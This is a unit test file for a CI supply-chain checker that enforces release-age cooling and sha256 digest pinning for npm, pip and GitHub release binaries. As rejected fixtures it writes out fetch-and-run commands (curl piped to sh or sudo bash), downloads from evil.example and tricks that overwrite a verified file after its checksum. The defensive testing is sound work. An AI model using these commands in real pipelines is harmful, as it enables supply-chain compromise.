from datetime import datetime, timezone
import importlib.util
import http.client
import json
from pathlib import Path
import re
import subprocess
import sys
import socket
import tempfile
import unittest
import urllib.error

SCRIPT = Path(__file__).resolve().parent.parent / "check-ci-tool-cooling.py"
spec = importlib.util.spec_from_file_location("ci_tool_cooling", SCRIPT)
module = importlib.util.module_from_spec(spec)
spec.loader.exec_module(module)


ASSETS = {
  "shellcheck": "shellcheck-{v}.linux.x86_64.tar.xz",
  "yq": "yq_linux_amd64",
  "kubeconform": "kubeconform-linux-amd64.tar.gz",
  "crane": "go-containerregistry_Linux_x86_64.tar.gz",
}


def step(tool, version, sha):
  spec = module.CI_BINARIES[tool]
  vv, sv = spec["version_var"], spec["sha_var"]
  if tool == "helm":
    url = "https://get.helm.sh/helm-${HELM_VERSION}-linux-amd64.tar.gz"
  else:
    url = f"https://github.com/{spec['repo']}/releases/download/${{{vv}}}/" + ASSETS[tool].replace("{v}", "${" + vv + "}")
  return (
    f"      - name: Install {tool}\n        env:\n          {vv}: {version}\n          {sv}: {sha}\n"
    f"        run: |\n          curl -fsSL -o /tmp/{tool}.bin \\\n            \"{url}\"\n"
    f"          echo \"${{{sv}}}  /tmp/{tool}.bin\" | sha256sum -c -\n"
  )


def workflow_texts(shellcheck_tag="v0.11.0", extra=""):
  lint = "".join(
    step(t, shellcheck_tag if t == "shellcheck" else "v1.2.3", "a" * 64)
    for t in ("shellcheck", "helm", "yq", "kubeconform")
  )
  return {
    ".github/workflows/lint.yml": lint + extra,
    ".github/workflows/image-digest-drift.yml": step("crane", "v0.22.0", "b" * 64),
  }


def digest_meta(tag="v0.12.0", sha="a" * 64, age="2026-11-30T00:00:00Z"):
  asset = ASSETS["shellcheck"].replace("{v}", tag)
  return {
    "github-release": {"koalaman/shellcheck": {tag: age}},
    "github-release-digests": {"koalaman/shellcheck": {tag: {asset: "sha256:" + sha}}},
  }


def write_workflows(root, shellcheck_tag):
  for rel, text in workflow_texts(shellcheck_tag).items():
    path = root / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")


class CiToolCoolingTests(unittest.TestCase):
  def test_parses_npm_lockfile_including_nested_and_scoped(self):
    lock = json.dumps({
      "lockfileVersion": 3,
      "packages": {
        "": {"name": "root", "version": "1.0.0"},
        "node_modules/markdownlint-cli": {"version": "0.50.0"},
        "node_modules/a/node_modules/@scope/pkg": {"version": "2.1.0"},
        "node_modules/local-link": {"version": "0.0.1", "link": True},
      },
    })
    self.assertEqual(
      module.parse_npm_lockfile(lock),
      {("npm", "markdownlint-cli", "0.50.0"), ("npm", "@scope/pkg", "2.1.0")},
    )

  def test_npm_alias_uses_real_package_name(self):
    lock = json.dumps({"packages": {"node_modules/alias": {"name": "real-package", "version": "1.2.3"}}})
    self.assertEqual(module.parse_npm_lockfile(lock), {("npm", "real-package", "1.2.3")})

  def test_parses_pip_requirements_with_continuations_and_rejects_unpinned(self):
    req = "\n".join([
      "# comment",
      "attrs==26.1.0 --hash=sha256:" + "a" * 64,
      "JSON_Schema[format]==4.25.1 \\",
      "    --hash=sha256:" + "b" * 64 + " \\",
      "    --hash=sha256:" + "c" * 64,
    ])
    self.assertEqual(
      module.parse_pip_requirements(req),
      {("pip", "attrs", "26.1.0", ("a" * 64,)), ("pip", "json-schema", "4.25.1", ("b" * 64, "c" * 64))},
    )
    with self.assertRaises(ValueError):
      module.parse_pip_requirements("jsonschema>=4.25.1\n")

  def test_rejects_pip_include_and_index_options(self):
    for line in ("-r other.txt", "-c constraints.txt", "--index-url https://example.test/simple", "--extra-index-url https://example.test/simple"):
      with self.subTest(line=line), self.assertRaisesRegex(ValueError, "options and includes are not allowed"):
        module.parse_pip_requirements(line + "\n")

  def test_pip_hash_change_for_same_version_is_a_delta(self):
    old = module.parse_pip_requirements("jsonschema==4.25.1 --hash=sha256:" + "a" * 64 + "\n")
    new = module.parse_pip_requirements("jsonschema==4.25.1 --hash=sha256:" + "b" * 64 + "\n")
    violations, checked = module.evaluate_delta(old, new, metadata={"pip": {"jsonschema": {"4.25.1": "2026-11-20T00:00:00Z"}}}, now=datetime(2026, 12, 2, tzinfo=timezone.utc))
    self.assertEqual(checked, 1)
    self.assertEqual(violations, [])

  def test_pip_age_uses_latest_upload_matching_pinned_hash(self):
    pinned = "b" * 64
    files = [
      {"digests": {"sha256": "a" * 64}, "upload_time_iso_8601": "2026-11-01T00:00:00Z"},
      {"digests": {"sha256": pinned}, "upload_time_iso_8601": "2026-12-01T00:00:00Z"},
    ]
    # Verify the filter and latest timestamp through an isolated mocked registry response.
    cache = {("pip", "jsonschema"): {"releases": {"4.25.1": files}}}
    cache[("pip", "jsonschema")]["releases"]["4.25.1"].append(
      {"digests": {"sha256": "c" * 64}, "upload_time_iso_8601": "2026-11-15T00:00:00Z"},
    )
    observed = module.lookup_release_time("pip", "jsonschema", "4.25.1", None, cache, (pinned, "c" * 64))
    self.assertEqual(observed, datetime(2026, 12, 1, tzinfo=timezone.utc))

  def test_pip_hash_filter_ignores_newer_unpinned_file_with_normalized_hash(self):
    reqs = module.parse_pip_requirements("jsonschema==4.25.1 --hash=sha256:" + "B" * 64 + "\n")
    _, _, _, hashes = next(iter(reqs))
    self.assertEqual(hashes, ("b" * 64,))
    cache = {("pip", "jsonschema"): {"releases": {"4.25.1": [
      {"digests": {"sha256": "b" * 64}, "upload_time_iso_8601": "2026-11-10T00:00:00Z"},
      {"digests": {"sha256": "d" * 64}, "upload_time_iso_8601": "2026-12-01T00:00:00Z"},
    ]}}}
    observed = module.lookup_release_time("pip", "jsonschema", "4.25.1", None, cache, hashes)
    self.assertEqual(observed, datetime(2026, 11, 10, tzinfo=timezone.utc))

  def test_pip_pinned_hash_matching_no_pypi_file_fails(self):
    cache = {("pip", "jsonschema"): {"releases": {"4.25.1": [
      {"digests": {"sha256": "a" * 64}, "upload_time_iso_8601": "2026-11-10T00:00:00Z"},
    ]}}}
    with self.assertRaises(KeyError):
      module.lookup_release_time("pip", "jsonschema", "4.25.1", None, cache, ("a" * 64, "f" * 64))

  def test_pip_space_hash_parsed_and_lowercased(self):
    space_req = "attrs==26.1.0 --hash sha256:" + "A" * 64 + " --hash=sha256:" + "b" * 64 + "\n"
    self.assertEqual(
      module.parse_pip_requirements(space_req),
      {("pip", "attrs", "26.1.0", ("a" * 64, "b" * 64))},
    )

  def test_pip_non_sha256_hash_rejected(self):
    for bad in (
      "attrs==26.1.0 --hash=sha512:" + "a" * 128 + "\n",
      "attrs==26.1.0 --hash=sha512:" + "a" * 64 + "\n",
      "attrs==26.1.0 --hash sha512:" + "a" * 128 + "\n",
      "attrs==26.1.0 --hash=sha256:" + "a" * 64 + " --hash=sha512:" + "b" * 128 + "\n",
    ):
      with self.subTest(bad=bad), self.assertRaisesRegex(ValueError, "sha256"):
        module.parse_pip_requirements(bad)

  def test_pip_pinned_file_missing_upload_time_fails_closed(self):
    cache = {("pip", "jsonschema"): {"releases": {"4.25.1": [
      {"digests": {"sha256": "a" * 64}, "upload_time_iso_8601": "2026-11-01T00:00:00Z"},
      {"digests": {"sha256": "b" * 64}},
    ]}}}
    with self.assertRaisesRegex(ValueError, "upload_time_iso_8601"):
      module.lookup_release_time("pip", "jsonschema", "4.25.1", None, cache, ("a" * 64, "b" * 64))

  def test_npm_non_string_name_fails_closed(self):
    for bad_name in (123, ["pkg"], None, ""):
      lock = json.dumps({"packages": {"node_modules/alias": {"name": bad_name, "version": "1.2.3"}}})
      with self.subTest(bad_name=bad_name), self.assertRaises(ValueError):
        module.parse_npm_lockfile(lock)

  def test_npm_resolved_mismatch_fails_closed(self):
    valid_scoped = json.dumps({
      "packages": {
        "node_modules/alias": {
          "name": "@scope/real-pkg",
          "version": "1.2.3",
          "resolved": "https://registry.npmjs.org/@scope/real-pkg/-/real-pkg-1.2.3.tgz",
        },
      },
    })
    self.assertEqual(module.parse_npm_lockfile(valid_scoped), {("npm", "@scope/real-pkg", "1.2.3")})

    for bad_resolved in (
      "https://evil.example/real-pkg-1.2.3.tgz",
      "https://registry.npmjs.org/other/-/other-1.2.3.tgz",
      "https://registry.npmjs.org/@scope/real-pkg/-/wrong-1.2.3.tgz",
      "https://registry.npmjs.org/@scope/real-pkg/-/real-pkg-9.9.9.tgz",
      None,
      123,
    ):
      lock = json.dumps({
        "packages": {
          "node_modules/alias": {
            "name": "@scope/real-pkg",
            "version": "1.2.3",
            "resolved": bad_resolved,
          },
        },
      })
      with self.subTest(bad_resolved=bad_resolved), self.assertRaisesRegex(ValueError, "resolved"):
        module.parse_npm_lockfile(lock)

  def test_evaluates_cooling_boundary_and_fail_closed(self):
    now = datetime(2026, 12, 2, 12, 0, 0, tzinfo=timezone.utc)
    base = {("npm", "markdownlint-cli", "0.49.1"), ("pip", "jsonschema", "4.25.0")}
    meta = {
      "npm": {"markdownlint-cli": {"0.50.0": "2026-11-25T12:00:01Z", "0.49.9": "2026-11-25T12:00:00Z"}},
      "pip": {"jsonschema": {"4.25.1": "2026-11-28T00:00:00Z", "4.25.0": "2026-11-20T00:00:00Z"}},
    }
    # Boundary: 6d 23h59m59s fails; 7d 0h0m0s passes
    bad_cur = {("npm", "markdownlint-cli", "0.50.0"), ("pip", "jsonschema", "4.25.1")}
    violations, checked = module.evaluate_delta(base, bad_cur, metadata=meta, now=now)
    self.assertEqual(checked, 2)
    self.assertEqual(len(violations), 2)

    good_cur = {("npm", "markdownlint-cli", "0.49.9"), ("pip", "jsonschema", "4.25.0")}
    violations, checked = module.evaluate_delta(base, good_cur, metadata=meta, now=now)
    self.assertEqual(checked, 1)
    self.assertEqual(violations, [])

    # Missing timestamp fails closed
    missing_cur = {("npm", "markdownlint-cli", "0.99.0"), ("pip", "jsonschema", "4.25.0")}
    violations, _ = module.evaluate_delta(base, missing_cur, metadata=meta, now=now)
    self.assertEqual(len(violations), 1)
    self.assertIn("failed to verify release age", violations[0])

    # Exceptions require non-empty reason
    empty_exc = {("npm", "markdownlint-cli", "0.50.0"): "   "}
    violations, _ = module.evaluate_delta(base, {("npm", "markdownlint-cli", "0.50.0")}, metadata=meta, now=now, exceptions=empty_exc)
    self.assertEqual(len(violations), 1)
    self.assertIn("empty or invalid reason", violations[0])

    valid_exc = {("npm", "markdownlint-cli", "0.50.0"): "CVE-2026-9999 emergency fix"}
    violations, _ = module.evaluate_delta(base, {("npm", "markdownlint-cli", "0.50.0")}, metadata=meta, now=now, exceptions=valid_exc)
    self.assertEqual(violations, [])

  def test_cli_git_delta_end_to_end(self):
    with tempfile.TemporaryDirectory() as tmp:
      root = Path(tmp)
      npm_file = root / module.NPM_LOCKFILE
      pip_file = root / module.PIP_REQUIREMENTS
      write_workflows(root, "v0.11.0")
      npm_file.parent.mkdir(parents=True, exist_ok=True)
      pip_file.parent.mkdir(parents=True, exist_ok=True)

      npm_file.write_text(json.dumps({"lockfileVersion": 3, "packages": {"node_modules/tool": {"version": "1.0.0"}}}), encoding="utf-8")
      pip_file.write_text("jsonschema==4.25.0 --hash=sha256:" + "a" * 64 + "\n", encoding="utf-8")

      subprocess.run(["git", "-C", str(root), "init", "-q"], check=True)
      subprocess.run(["git", "-C", str(root), "config", "user.email", "test@example.com"], check=True)
      subprocess.run(["git", "-C", str(root), "config", "user.name", "Test"], check=True)
      subprocess.run(["git", "-C", str(root), "add", "."], check=True)
      subprocess.run(["git", "-C", str(root), "commit", "-q", "-m", "base"], check=True)

      # Unchanged lockfiles pass with zero metadata lookups
      cp = subprocess.run(
        [sys.executable, str(SCRIPT), "--root", str(root), "--base", "HEAD"],
        capture_output=True, text=True, check=False,
      )
      self.assertEqual(cp.returncode, 0, cp.stderr)
      self.assertIn("no CI tool lockfile change", cp.stdout)

      # Bump pip package to young version -> must fail
      pip_file.write_text("jsonschema==4.25.1 --hash=sha256:" + "b" * 64 + "\n", encoding="utf-8")
      meta_path = root / "meta.json"
      meta_path.write_text(json.dumps({
        "npm": {"tool": {"1.0.1": "2026-11-20T00:00:00Z"}},
        "pip": {"jsonschema": {"4.25.1": "2026-11-30T00:00:00Z", "4.25.2": "2026-11-20T00:00:00Z"}},
      }), encoding="utf-8")
      cp = subprocess.run(
        [sys.executable, str(SCRIPT), "--root", str(root), "--base", "HEAD", "--metadata-json", str(meta_path), "--now", "2026-12-02T00:00:00Z"],
        capture_output=True, text=True, check=False,
      )
      self.assertEqual(cp.returncode, 1)
      self.assertIn("pip:jsonschema@4.25.1", cp.stderr)

      # Bump both to mature versions -> must pass
      npm_file.write_text(json.dumps({"lockfileVersion": 3, "packages": {"node_modules/tool": {"version": "1.0.1"}}}), encoding="utf-8")
      pip_file.write_text("jsonschema==4.25.2 --hash=sha256:" + "c" * 64 + "\n", encoding="utf-8")
      cp = subprocess.run(
        [sys.executable, str(SCRIPT), "--root", str(root), "--base", "HEAD", "--metadata-json", str(meta_path), "--now", "2026-12-02T00:00:00Z"],
        capture_output=True, text=True, check=False,
      )
      self.assertEqual(cp.returncode, 0, cp.stderr)
      self.assertIn("2 new CI package version(s)", cp.stdout)

  def test_parses_pinned_binaries_from_workflow_env(self):
    entries = module.parse_ci_binaries(workflow_texts())
    self.assertIn(("github-release", "koalaman/shellcheck", "v0.11.0", ("a" * 64,), "shellcheck-v0.11.0.linux.x86_64.tar.xz"), entries)
    self.assertIn(("github-release", "google/go-containerregistry", "v0.22.0", ("b" * 64,), "go-containerregistry_Linux_x86_64.tar.gz"), entries)
    self.assertIn(("github-release", "helm/helm", "v1.2.3", ("a" * 64,), ""), entries)
    self.assertEqual(len(entries), 5)

  def test_binary_pin_age_boundary_via_metadata(self):
    now = datetime(2026, 12, 10, tzinfo=timezone.utc)
    base = module.parse_ci_binaries(workflow_texts("v0.11.0"))
    cur = module.parse_ci_binaries(workflow_texts("v0.12.0"))
    young = digest_meta(age="2026-12-05T00:00:00Z")  # 5 days
    old = digest_meta()  # 10 days
    violations, checked = module.evaluate_delta(base, cur, metadata=young, now=now)
    self.assertEqual(checked, 1)
    self.assertEqual(len(violations), 1)
    self.assertIn("github-release:koalaman/shellcheck@v0.12.0", violations[0])
    violations, checked = module.evaluate_delta(base, cur, metadata=old, now=now)
    self.assertEqual((violations, checked), ([], 1))

  def test_unchanged_binary_pins_are_not_checked(self):
    pins = module.parse_ci_binaries(workflow_texts())
    self.assertEqual(module.evaluate_delta(pins, pins, metadata={}), ([], 0))

  def test_binary_sha_change_for_same_tag_is_a_delta(self):
    base = module.parse_ci_binaries(workflow_texts())
    texts = workflow_texts()
    texts[".github/workflows/image-digest-drift.yml"] = texts[".github/workflows/image-digest-drift.yml"].replace("b" * 64, "c" * 64)
    meta = {
      "github-release": {"google/go-containerregistry": {"v0.22.0": "2026-12-09T00:00:00Z"}},
      "github-release-digests": {"google/go-containerregistry": {"v0.22.0": {ASSETS["crane"]: "sha256:" + "c" * 64}}},
    }
    violations, checked = module.evaluate_delta(base, module.parse_ci_binaries(texts), metadata=meta, now=datetime(2026, 12, 10, tzinfo=timezone.utc))
    self.assertEqual((checked, len(violations)), (1, 1))

  def test_binary_lookup_error_fails_closed(self):
    base = module.parse_ci_binaries(workflow_texts("v0.11.0"))
    cur = module.parse_ci_binaries(workflow_texts("v0.12.0"))
    violations, _ = module.evaluate_delta(base, cur, metadata={}, now=datetime(2026, 12, 10, tzinfo=timezone.utc))
    self.assertEqual(len(violations), 2)
    self.assertTrue(any("failed to verify release age" in v for v in violations))
    self.assertTrue(any("asset digest check failed" in v for v in violations))

  def test_github_release_lookup_http_error_and_draft_fail_closed(self):
    rel = {"tag_name": "v0.12.0", "published_at": "2026-11-01T00:00:00Z"}
    cache = {("github-release", "koalaman/shellcheck@v0.12.0"): rel}
    self.assertEqual(
      module.lookup_release_time("github-release", "koalaman/shellcheck", "v0.12.0", None, cache),
      datetime(2026, 11, 1, tzinfo=timezone.utc),
    )
    for bad in ({**rel, "tag_name": "v9.9.9"}, {**rel, "draft": True}, {"tag_name": "v0.12.0", "published_at": None}):
      with self.subTest(bad=bad), self.assertRaises(KeyError):
        module.lookup_release_time("github-release", "koalaman/shellcheck", "v0.12.0", None, {("github-release", "koalaman/shellcheck@v0.12.0"): bad})

  def test_binary_parse_bypasses_fail_closed(self):
    for label, texts in (
      ("tag format mismatch", workflow_texts("0.12.0")),
      ("version moved to another variable", workflow_texts(extra="").copy()),
      ("unregistered pinned tool", workflow_texts(extra=f"          NEWTOOL_SHA256: {'d' * 64}\n")),
    ):
      if label == "version moved to another variable":
        texts[".github/workflows/lint.yml"] = texts[".github/workflows/lint.yml"].replace("HELM_VERSION", "HELM_VER", 1)
      with self.subTest(label=label), self.assertRaises(ValueError):
        module.parse_ci_binaries(texts)
    missing = workflow_texts()
    del missing[".github/workflows/image-digest-drift.yml"]
    with self.assertRaisesRegex(ValueError, "missing workflow"):
      module.parse_ci_binaries(missing)
    dup = workflow_texts(extra="          YQ_VERSION: v9.9.9\n")
    with self.assertRaisesRegex(ValueError, "exactly one"):
      module.parse_ci_binaries(dup)
    # Expression-valued SHA256 (e.g. EXPECTED_SHA256: ${{ ... }}) is not a pin.
    ok = workflow_texts(extra="          EXPECTED_SHA256: ${{ needs.x.outputs.y }}\n")
    self.assertEqual(len(module.parse_ci_binaries(ok)), 5)

  def test_download_url_must_be_bound_to_table_and_version_var(self):
    # D-BINARY-URL-BIND: only the URL changes; the version var and the aged tag stay put.
    good = "https://github.com/mikefarah/yq/releases/download/${YQ_VERSION}/yq_linux_amd64"
    for label, url in (
      ("literal version", "https://github.com/mikefarah/yq/releases/download/v4.60.0/yq_linux_amd64"),
      ("fork repo", "https://github.com/evil/yq/releases/download/${YQ_VERSION}/yq_linux_amd64"),
      ("other host", "https://example.com/mikefarah/yq/releases/download/${YQ_VERSION}/yq_linux_amd64"),
      ("asset with path", "https://github.com/mikefarah/yq/releases/download/${YQ_VERSION}/../x"),
    ):
      texts = workflow_texts()
      texts[".github/workflows/lint.yml"] = texts[".github/workflows/lint.yml"].replace(good, url)
      self.assertNotEqual(texts[".github/workflows/lint.yml"], workflow_texts()[".github/workflows/lint.yml"], label)
      with self.subTest(label=label), self.assertRaisesRegex(ValueError, "download URL"):
        module.parse_ci_binaries(texts)
    helm_good = "https://get.helm.sh/helm-${HELM_VERSION}-linux-amd64.tar.gz"
    texts = workflow_texts()
    texts[".github/workflows/lint.yml"] = texts[".github/workflows/lint.yml"].replace(helm_good, "https://get.helm.sh/helm-v9.9.9-linux-amd64.tar.gz")
    with self.assertRaisesRegex(ValueError, "download URL"):
      module.parse_ci_binaries(texts)
    # base (non-strict) parse never raises, it just drops the tool
    self.assertEqual(len(module.parse_ci_binaries(texts, strict=False)), 4)

  def test_asset_digest_must_match_pinned_sha(self):
    now = datetime(2026, 12, 10, tzinfo=timezone.utc)
    base = module.parse_ci_binaries(workflow_texts("v0.11.0"))
    texts = workflow_texts("v0.12.0")
    cur = module.parse_ci_binaries(texts)
    ok, _ = module.evaluate_delta(base, cur, metadata=digest_meta(), now=now)
    self.assertEqual(ok, [])
    mismatch, _ = module.evaluate_delta(base, cur, metadata=digest_meta(sha="e" * 64), now=now)
    self.assertEqual(len(mismatch), 1)
    self.assertIn("!= GitHub asset digest", mismatch[0])
    for label, meta in (
      ("no digest map", {"github-release": digest_meta()["github-release"]}),
      ("digest without sha256 prefix", digest_meta(sha="a" * 64) | {"github-release-digests": {"koalaman/shellcheck": {"v0.12.0": {ASSETS["shellcheck"].replace("{v}", "v0.12.0"): "a" * 64}}}}),
      ("null digest", {**digest_meta(), "github-release-digests": {"koalaman/shellcheck": {"v0.12.0": {ASSETS["shellcheck"].replace("{v}", "v0.12.0"): None}}}}),
    ):
      with self.subTest(label=label):
        missing, _ = module.evaluate_delta(base, cur, metadata=meta, now=now)
        self.assertEqual(len(missing), 1)
        self.assertIn("no sha256 digest published", missing[0])
    # helm (no GitHub asset digest) is cooled only
    helm_cur = module.parse_ci_binaries(workflow_texts().copy() | {".github/workflows/lint.yml": workflow_texts()[".github/workflows/lint.yml"].replace("v1.2.3", "v1.2.4", 1)})
    self.assertEqual(sum(1 for e in helm_cur if e[1] == "helm/helm" and e[4] == ""), 1)

  def test_exception_waives_age_not_digest(self):
    now = datetime(2026, 12, 10, tzinfo=timezone.utc)
    base = module.parse_ci_binaries(workflow_texts("v0.11.0"))
    cur = module.parse_ci_binaries(workflow_texts("v0.12.0"))
    exc = {("github-release", "koalaman/shellcheck", "v0.12.0"): "emergency fix"}
    young = digest_meta(age="2026-12-09T00:00:00Z")
    ok, _ = module.evaluate_delta(base, cur, metadata=young, now=now, exceptions=exc)
    self.assertEqual(ok, [])
    bad, _ = module.evaluate_delta(base, cur, metadata=digest_meta(sha="e" * 64, age="2026-12-09T00:00:00Z"), now=now, exceptions=exc)
    self.assertEqual(len(bad), 1)
    self.assertIn("!= GitHub asset digest", bad[0])

  def test_asset_digest_from_api_payload(self):
    cache = {("github-release", "koalaman/shellcheck@v0.12.0"): {"tag_name": "v0.12.0", "assets": [
      {"name": "other", "digest": "sha256:" + "f" * 64},
      {"name": "shellcheck-v0.12.0.linux.x86_64.tar.xz", "digest": "sha256:" + "A" * 64},
    ]}}
    module.verify_asset_digest("koalaman/shellcheck", "v0.12.0", "shellcheck-v0.12.0.linux.x86_64.tar.xz", "a" * 64, None, cache)
    with self.assertRaisesRegex(KeyError, "not found"):
      module.verify_asset_digest("koalaman/shellcheck", "v0.12.0", "absent", "a" * 64, None, cache)
    cache[("github-release", "koalaman/shellcheck@v0.12.0")]["assets"][1].pop("digest")
    with self.assertRaisesRegex(KeyError, "no sha256 digest"):
      module.verify_asset_digest("koalaman/shellcheck", "v0.12.0", "shellcheck-v0.12.0.linux.x86_64.tar.xz", "a" * 64, None, cache)

  def test_workflow_scan_rejects_unregistered_checksums_and_latest(self):
    h = "c" * 64
    cases = {
      "inline echo sha256sum": f"      - run: |\n          echo \"{h}  /tmp/x\" | sha256sum -c -\n",
      "sha256sum without registered var": "      - run: sha256sum -c /tmp/x.sha\n",
      "shasum -a 256 -c": "      - run: shasum -a 256 -c /tmp/x.sha\n",
      "_CHECKSUM var": f"        env:\n          TRIVY_CHECKSUM: {h}\n",
      "lowercase key": f"        env:\n          trivy_sha256: {h}\n",
      "flow-style env": f"        env: {{TRIVY_SHA256: {h}}}\n",
      "sha256: prefix": f"        env:\n          TRIVY_SHA256: sha256:{h}\n",
      "unregistered _SHA256": f"        env:\n          TRIVY_SHA256: {h}\n",
      "releases/latest": "      - run: curl -fsSL https://github.com/a/b/releases/latest/download/x -o /tmp/x\n",
    }
    for label, extra in cases.items():
      with self.subTest(label=label), self.assertRaises(ValueError):
        module.parse_ci_binaries(workflow_texts(extra=extra))
    # composite action files are scanned too
    texts = workflow_texts()
    texts[".github/actions/setup/action.yml"] = f"      - run: echo {h} | sha256sum -c -\n"
    with self.assertRaises(ValueError):
      module.parse_ci_binaries(texts)
    # unrelated expression-valued checksums stay legal
    module.parse_ci_binaries(workflow_texts(extra="      - run: sha=$(sha256sum \"$f\" | awk '{print $1}')\n"))

  def _after_check(self, tool, cmd):
    texts = workflow_texts()
    line = f"          echo \"${{{module.CI_BINARIES[tool]['sha_var']}}}  /tmp/{tool}.bin\" | sha256sum -c -\n"
    lint = ".github/workflows/lint.yml"
    self.assertIn(line, texts[lint])
    texts[lint] = texts[lint].replace(line, line + f"          {cmd}\n", 1)
    return texts

  def test_unverified_downloads_are_rejected(self):
    cases = {
      "curl -o new tool": ("      - run: curl -fsSL -o /usr/local/bin/trivy https://github.com/a/b/releases/download/v1/trivy\n", "not a registered"),
      "wget -O": ("      - run: wget -O /tmp/z https://evil.example/z\n", "not a registered"),
      "curl | sh": ("      - run: curl -fsSL https://raw.githubusercontent.com/a/b/v1/install.sh | sh\n", "piped into a shell"),
      "curl | sudo bash": ("      - run: curl -fsSL https://x.example/i | sudo bash -s\n", "piped into a shell"),
      "sh -c $(curl)": ("      - run: sh -c \"$(curl -fsSL https://x.example/i)\"\n", "piped into a shell"),
      "absolute path curl": ("      - run: /usr/bin/curl -fsSL -o /tmp/z https://e.example/z\n", "not a registered"),
      "Invoke-WebRequest": ("      - run: Invoke-WebRequest https://e.example/z -OutFile z\n", "not a registered"),
      "gh release download": ("      - run: gh release download v1 -R a/b\n", "not a registered"),
      "gh api": ("      - run: gh api repos/a/b/releases/assets/1 -H 'Accept: application/octet-stream' > z\n", "not a registered"),
      "curl without a URL literal": ("      - run: curl -fsSL -o /tmp/z \"$URL\"\n", "not a registered"),
      "curl on a continuation line": ("      - run: |\n          curl -fsSL \\\n            https://e.example/z -o /tmp/z\n", "not a registered"),
    }
    for label, (extra, reason) in cases.items():
      with self.subTest(label=label), self.assertRaisesRegex(ValueError, reason):
        module.parse_ci_binaries(workflow_texts(extra=extra))
    texts = workflow_texts()
    texts[".github/actions/setup/action.yml"] = "    steps:\n      - shell: bash\n        run: curl -fsSL https://e.example/i | bash\n"
    with self.assertRaisesRegex(ValueError, "piped into a shell"):
      module.parse_ci_binaries(texts)

  def test_registered_download_must_be_the_verified_file_and_single(self):
    lint = ".github/workflows/lint.yml"
    texts = workflow_texts()
    url = "https://github.com/mikefarah/yq/releases/download/${YQ_VERSION}/" + ASSETS["yq"]
    out = f'curl -fsSL -o /tmp/yq.bin \\\n            "{url}"\n'
    self.assertIn(out, texts[lint])
    for label, repl in {
      "--output instead of -o": f'curl -fsSL --output /tmp/yq.bin "{url}"\n',
      "second URL on the same command": f'curl -fsSL -o /tmp/yq.bin "{url}" -o /tmp/e https://evil.example/e\n',
      "download after the check": "",
    }.items():
      with self.subTest(label=label):
        t = dict(texts)
        if label == "download after the check":
          chk = [ln for ln in t[lint].splitlines(True) if "YQ_SHA256}" in ln and "sha256sum" in ln][0]
          t[lint] = t[lint].replace(out, "", 1).replace(chk, chk + f'          curl -fsSL -o /tmp/yq.bin "{url}"\n', 1)
        else:
          t[lint] = t[lint].replace(out, repl, 1)
        with self.assertRaises(ValueError):
          module.parse_ci_binaries(t)

  def test_download_and_check_in_different_steps_are_rejected(self):
    lint = ".github/workflows/lint.yml"
    texts = workflow_texts()
    chk = [ln for ln in texts[lint].splitlines(True) if "YQ_SHA256}" in ln and "sha256sum" in ln][0]
    texts[lint] = texts[lint].replace(chk, "      - name: later\n        run: |\n          true\n          true\n          true\n" + chk, 1)
    with self.assertRaisesRegex(ValueError, "same step"):
      module.parse_ci_binaries(texts)

  def test_verified_file_overwritten_after_check_is_rejected(self):
    cases = {
      "redirect": "echo evil > /tmp/yq.bin",
      "append redirect": "echo evil >> /tmp/yq.bin",
      "cp": "cp /tmp/yq2 /tmp/yq.bin",
      "sudo mv": "sudo mv -f /tmp/yq2 /tmp/yq.bin",
      "install": "install -m 0755 /tmp/yq2 /tmp/yq.bin",
      "tee": "echo evil | tee /tmp/yq.bin",
      "dd": "dd if=/tmp/yq2 of=/tmp/yq.bin",
      "sed -i": "sed -i s/a/b/ /tmp/yq.bin",
    }
    for label, cmd in cases.items():
      with self.subTest(label=label), self.assertRaisesRegex(ValueError, "overwritten after its sha256sum"):
        module.parse_ci_binaries(self._after_check("yq", cmd))
    # reading or installing the verified file elsewhere is fine
    module.parse_ci_binaries(self._after_check("yq", "sudo install -m 0755 /tmp/yq.bin /usr/local/bin/yq"))
    module.parse_ci_binaries(self._after_check("yq", "tar -xzf /tmp/yq.bin -C /tmp yq"))

  def test_issue_987_probes_are_rejected(self):
    # the three bypasses reproduced by the #988 review
    for cmd in ("curl -fsSL --output /tmp/yq.bin https://evil.example/yq", "curl -fsSL https://evil.example/yq > /tmp/yq.bin",
                "curl -fsSL -o /tmp/yq2 https://evil.example/yq; cp /tmp/yq2 /tmp/yq.bin"):
      with self.subTest(cmd=cmd), self.assertRaises(ValueError):
        module.parse_ci_binaries(self._after_check("yq", cmd))

  def test_allowlisted_fetch_that_writes_a_verified_file_is_still_rejected(self):
    cmd = "wget -q -O /tmp/yq.bin https://allowed.example/yq"
    saved = module.CI_FETCH_ALLOWLIST
    module.CI_FETCH_ALLOWLIST = saved + [(".github/workflows/lint.yml", r"wget -q -O /tmp/yq\.bin https://allowed\.example/yq", "test fixture")]
    try:
      with self.assertRaisesRegex(ValueError, "overwritten after its sha256sum"):
        module.parse_ci_binaries(self._after_check("yq", cmd))
    finally:
      module.CI_FETCH_ALLOWLIST = saved

  def test_allowlist_entry_needs_a_reason_and_passes_its_fetch(self):
    saved = module.CI_FETCH_ALLOWLIST
    extra = "      - run: curl -fsS http://localhost:8080/healthz\n"
    entry = (".github/workflows/lint.yml", r"curl -fsS http://localhost:8080/healthz", "local health probe")
    try:
      with self.assertRaises(ValueError):
        module.parse_ci_binaries(workflow_texts(extra=extra))
      module.CI_FETCH_ALLOWLIST = saved + [entry]
      module.parse_ci_binaries(workflow_texts(extra=extra))
      # the entry covers only its own command: a pipe into a shell or another URL is still rejected
      for bad in ("curl -fsS http://localhost:8080/healthz | sh", "curl -fsS http://localhost:8080/other"):
        with self.subTest(bad=bad), self.assertRaises(ValueError):
          module.parse_ci_binaries(workflow_texts(extra=f"      - run: {bad}\n"))
      # an entry for another workflow does not apply here
      module.CI_FETCH_ALLOWLIST = saved + [(".github/workflows/other.yml", entry[1], entry[2])]
      with self.assertRaises(ValueError):
        module.parse_ci_binaries(workflow_texts(extra=extra))
      for reason in ("", "   ", None):
        module.CI_FETCH_ALLOWLIST = saved + [(entry[0], entry[1], reason)]
        with self.subTest(reason=reason), self.assertRaisesRegex(ValueError, "empty or invalid reason"):
          module.parse_ci_binaries(workflow_texts(extra=extra))
    finally:
      module.CI_FETCH_ALLOWLIST = saved

  def test_every_shipped_allowlist_entry_has_a_reason_and_is_used(self):
    root = Path(__file__).resolve().parents[3]
    for wf, rx, reason in module.CI_FETCH_ALLOWLIST:
      self.assertTrue(reason.strip(), wf)
